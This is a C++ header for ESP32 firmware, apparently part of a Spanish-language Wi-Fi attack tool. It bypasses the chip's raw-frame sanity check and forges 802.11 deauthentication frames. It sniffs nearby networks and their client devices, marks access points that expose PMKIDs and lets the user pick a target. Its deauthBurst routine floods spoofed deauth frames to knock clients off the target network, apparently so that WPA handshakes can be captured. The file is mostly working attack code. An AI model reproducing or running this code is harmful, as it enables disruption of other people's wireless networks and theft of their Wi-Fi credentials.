#pragma once
#include <WiFi.h>
#include "esp_wifi.h"
#include "tipos.h"

extern "C" int ieee80211_raw_frame_sanity_check(int32_t a, int32_t b, int32_t c) { return 0; }

#define MAX_APS         40
#define MAX_STATIONS    60
#define MAX_PMKID       10
#define PRINT_INTERVAL  6000
#define HOP_BASE_MS     150
#define HOP_ACTIVE_MS   300
#define DEAUTH_INTERVAL 100
#define BURST_FRAMES    5

const uint8_t channels[] = {1,2,3,4,5,6,7,8,9,10,11,12,13};
const uint8_t numChannels = sizeof(channels)/sizeof(channels[0]);
uint8_t channelIndex = 0;

ap_t        apList[MAX_APS];
station_t   staList[MAX_STATIONS];
uint32_t    channelActivity[14] = {0};

unsigned long lastHop=0, lastPrint=0;
volatile uint32_t pktCount=0;

bool    targetSet=false, targetByBssid=false;
char    targetSsid[33]={0};
uint8_t targetBssid[6]={0};
uint8_t targetChannel=1, lastSetChannel=0;

String  g_activeMode = "";
bool    g_stopRequest = false;
uint32_t g_deauthSent = 0;

uint8_t deauthFrame[26] = {
  0xC0,0x00, 0x00,0x00,
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
  0x00,0x00,0x00,0x00,0x00,0x00,
  0x00,0x00,0x00,0x00,0x00,0x00,
  0x00,0x00, 0x01,0x00
};

typedef struct {
  uint8_t frame_ctrl[2]; uint8_t duration[2];
  uint8_t addr1[6]; uint8_t addr2[6]; uint8_t addr3[6];
  uint8_t seq_ctrl[2];
} wifi_mac_hdr_t;

void handshake_sniff(const uint8_t* p, uint16_t len, const wifi_mac_hdr_t* hdr, uint8_t fsub);
void pmkid_sniff   (const uint8_t* p, uint16_t len, const wifi_mac_hdr_t* hdr, uint8_t fsub);

bool sameMac(const uint8_t*a,const uint8_t*b){for(int i=0;i<6;i++)if(a[i]!=b[i])return false;return true;}
bool isZeroMac(const uint8_t*m){for(int i=0;i<6;i++)if(m[i]!=0)return false;return true;}
void macToStr(const uint8_t*m,char*o){sprintf(o,"%02X:%02X:%02X:%02X:%02X:%02X",m[0],m[1],m[2],m[3],m[4],m[5]);}
bool isRandomized(const uint8_t*m){return (m[0]&0x02)!=0;}

const char* ssidByBssid(const uint8_t*b){
  for(int i=0;i<MAX_APS;i++) if(apList[i].used&&sameMac(apList[i].bssid,b)) return apList[i].ssid;
  return "";
}
ap_t* apByBssid(const uint8_t*b){
  for(int i=0;i<MAX_APS;i++) if(apList[i].used&&sameMac(apList[i].bssid,b)) return &apList[i];
  return nullptr;
}
void addAP(const uint8_t*bssid,const char*ssid,int8_t rssi,uint8_t ch){
  for(int i=0;i<MAX_APS;i++) if(apList[i].used&&sameMac(apList[i].bssid,bssid)){apList[i].rssi=rssi;apList[i].channel=ch;return;}
  for(int i=0;i<MAX_APS;i++) if(!apList[i].used){
    memcpy(apList[i].bssid,bssid,6); strncpy(apList[i].ssid,ssid,32); apList[i].ssid[32]=0;
    apList[i].rssi=rssi; apList[i].channel=ch; apList[i].used=true; return;
  }
}
void addStation(const uint8_t*mac,const uint8_t*bssid,int8_t rssi,uint8_t ch){
  if(mac[0]&0x01) return;
  for(int i=0;i<MAX_STATIONS;i++) if(staList[i].used&&sameMac(staList[i].mac,mac)){
    staList[i].rssi=rssi; staList[i].channel=ch;
    if(!staList[i].associated&&bssid&&!isZeroMac(bssid)){memcpy(staList[i].bssid,bssid,6);staList[i].associated=true;}
    return;
  }
  for(int i=0;i<MAX_STATIONS;i++) if(!staList[i].used){
    memcpy(staList[i].mac,mac,6); staList[i].rssi=rssi; staList[i].channel=ch;
    staList[i].randomized=isRandomized(mac);
    if(bssid&&!isZeroMac(bssid)){memcpy(staList[i].bssid,bssid,6);staList[i].associated=true;}
    staList[i].used=true; return;
  }
}
bool isClientOfTarget(const station_t*s){
  if(!s->associated) return false;
  if(targetByBssid) return sameMac(s->bssid,targetBssid);
  return strcmp(ssidByBssid(s->bssid),targetSsid)==0;
}
const uint8_t* targetBssidPtr(){
  if(targetByBssid) return targetBssid;
  for(int i=0;i<MAX_APS;i++) if(apList[i].used&&strcmp(apList[i].ssid,targetSsid)==0) return apList[i].bssid;
  return nullptr;
}

void deauthDir(const uint8_t*dst,const uint8_t*src,const uint8_t*bssid){
  memcpy(&deauthFrame[4],dst,6); memcpy(&deauthFrame[10],src,6); memcpy(&deauthFrame[16],bssid,6);
  esp_wifi_80211_tx(WIFI_IF_STA,deauthFrame,26,false);
}
void deauthBurst(){
  const uint8_t* ap=targetBssidPtr(); if(!ap) return;
  bool any=false;
  for(int i=0;i<MAX_STATIONS;i++){
    if(!staList[i].used||!isClientOfTarget(&staList[i])) continue;
    any=true;
    for(int b=0;b<BURST_FRAMES;b++) deauthDir(staList[i].mac, ap, ap);
    for(int b=0;b<BURST_FRAMES;b++) deauthDir(ap, staList[i].mac, ap);
  }
  if(!any){uint8_t bc[6]={0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};for(int b=0;b<BURST_FRAMES;b++)deauthDir(bc,ap,ap);}
  g_deauthSent++;
}

void sniffer_cb(void*buf,wifi_promiscuous_pkt_type_t type){
  pktCount++;
  wifi_promiscuous_pkt_t*pkt=(wifi_promiscuous_pkt_t*)buf;
  const uint8_t*p=pkt->payload;
  const wifi_mac_hdr_t*hdr=(wifi_mac_hdr_t*)p;
  uint16_t len=pkt->rx_ctrl.sig_len;
  int8_t rssi=pkt->rx_ctrl.rssi;
  uint8_t ch=pkt->rx_ctrl.channel;
  if(ch<=13) channelActivity[ch]++;

  uint8_t ftype=(p[0]&0x0C)>>2, fsub=(p[0]&0xF0)>>4;
  bool toDS=(p[1]&0x01)!=0, fromDS=(p[1]&0x02)!=0;

  if(ftype==0){
    if(fsub==8||fsub==5){
      uint8_t sl=p[37]; if(sl>32) sl=32;
      char ssid[33]={0}; for(int i=0;i<sl;i++) ssid[i]=p[38+i];
      if(sl==0) strcpy(ssid,"<oculta>");
      addAP(hdr->addr2,ssid,rssi,ch);
    } else if(fsub==4){
      addStation(hdr->addr2,nullptr,rssi,ch);
    }
  } else if(ftype==2){
    if(toDS&&!fromDS)      addStation(hdr->addr2,hdr->addr1,rssi,ch);
    else if(!toDS&&fromDS) addStation(hdr->addr1,hdr->addr2,rssi,ch);
    else                   addStation(hdr->addr2,nullptr,rssi,ch);
    handshake_sniff(p,len,hdr,fsub);
    pmkid_sniff(p,len,hdr,fsub);
  }
}

void clearTarget(){
  targetSet=false; targetSsid[0]=0; lastSetChannel=0;
  Serial.println(">> objetivo liberado. escaneando todos los canales.");
}
void setTargetByIndex(int idx){
  if(idx<0||idx>=MAX_APS||!apList[idx].used){Serial.println(">> indice invalido.");return;}
  if(g_activeMode!=""){Serial.println(">> hay un modo activo. escribi 'stop' antes de cambiar de objetivo.");return;}
  targetSet=true; targetByBssid=true;
  memcpy(targetBssid,apList[idx].bssid,6); strncpy(targetSsid,apList[idx].ssid,32); targetSsid[32]=0;
  targetChannel=apList[idx].channel; lastSetChannel=0;
  Serial.printf(">> objetivo: \"%s\" canal %d.\n",targetSsid,targetChannel);
}

bool core_handleCommand(String cmd){
  if(cmd.equalsIgnoreCase("all")){ clearTarget(); return true; }
  if(cmd.equalsIgnoreCase("stop")){
    if(g_activeMode=="") Serial.println(">> no hay ningun modo activo.");
    else g_stopRequest=true;
    return true;
  }
  if(cmd.startsWith("target ")){ setTargetByIndex(cmd.substring(7).toInt()); return true; }
  bool num=true; for(unsigned i=0;i<cmd.length();i++) if(!isDigit(cmd.charAt(i))){num=false;break;}
  if(num && cmd.length()){ setTargetByIndex(cmd.toInt()); return true; }
  return false;
}

uint32_t hopDelay(){uint8_t ch=channels[channelIndex];return (channelActivity[ch]>10)?HOP_ACTIVE_MS:HOP_BASE_MS;}

void printStatusBase(){
  char m[18];
  Serial.println("\n==================== ESTADO ====================");
  Serial.printf("  Paquetes: %lu",pktCount);
  if(targetSet) Serial.printf("  |  OBJETIVO: \"%s\" (ch %d)",targetSsid,targetChannel);
  Serial.printf("  |  modo: %s\n", g_activeMode==""?"libre":g_activeMode.c_str());
  Serial.println("  (escribi 'help' para ver los comandos)");

  Serial.println("\n[ ACCESS POINTS ]   M1=vimos handshake  PMKID=vulnerable");
  Serial.println("  #  SSID                              BSSID              Ch  M1   PMKID");
  for(int i=0;i<MAX_APS;i++){ if(!apList[i].used)continue; macToStr(apList[i].bssid,m);
    bool t=targetSet&&targetByBssid&&sameMac(apList[i].bssid,targetBssid);
    Serial.printf("  %s%-2d %-32s  %s  %2d  %-3s  %s\n",t?">":" ",i,apList[i].ssid,m,apList[i].channel,
      apList[i].m1Seen?"si":"-", apList[i].pmkidPresent?"SI(!)":"no");
  }
  if(targetSet){
    Serial.printf("\n[ CLIENTES DE: %s ]\n",targetSsid);
    bool any=false;
    for(int i=0;i<MAX_STATIONS;i++){ if(!staList[i].used||!isClientOfTarget(&staList[i]))continue;
      any=true; macToStr(staList[i].mac,m);
      Serial.printf("  %s  ch %2d  %d dBm  %s\n",m,staList[i].channel,staList[i].rssi,
        staList[i].randomized?"(aleatoria)":"(real)");
    }
    if(!any) Serial.println("  (sin clientes capturados aun)");
  }
  Serial.println("================================================");
}

void core_init(){
  WiFi.mode(WIFI_STA); esp_wifi_set_ps(WIFI_PS_NONE); esp_wifi_set_promiscuous(false);
  wifi_promiscuous_filter_t f; f.filter_mask=WIFI_PROMIS_FILTER_MASK_MGMT|WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&f);
  esp_wifi_set_promiscuous_rx_cb(&sniffer_cb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(channels[0],WIFI_SECOND_CHAN_NONE);
}

void core_loop(){
  unsigned long now=millis();
  if(targetSet){
    if(targetChannel!=lastSetChannel){esp_wifi_set_channel(targetChannel,WIFI_SECOND_CHAN_NONE);lastSetChannel=targetChannel;}
  } else {
    if(now-lastHop>=hopDelay()){lastHop=now;channelIndex=(channelIndex+1)%numChannels;esp_wifi_set_channel(channels[channelIndex],WIFI_SECOND_CHAN_NONE);}
  }
  if(now-lastPrint>=PRINT_INTERVAL){lastPrint=now;printStatusBase();}
}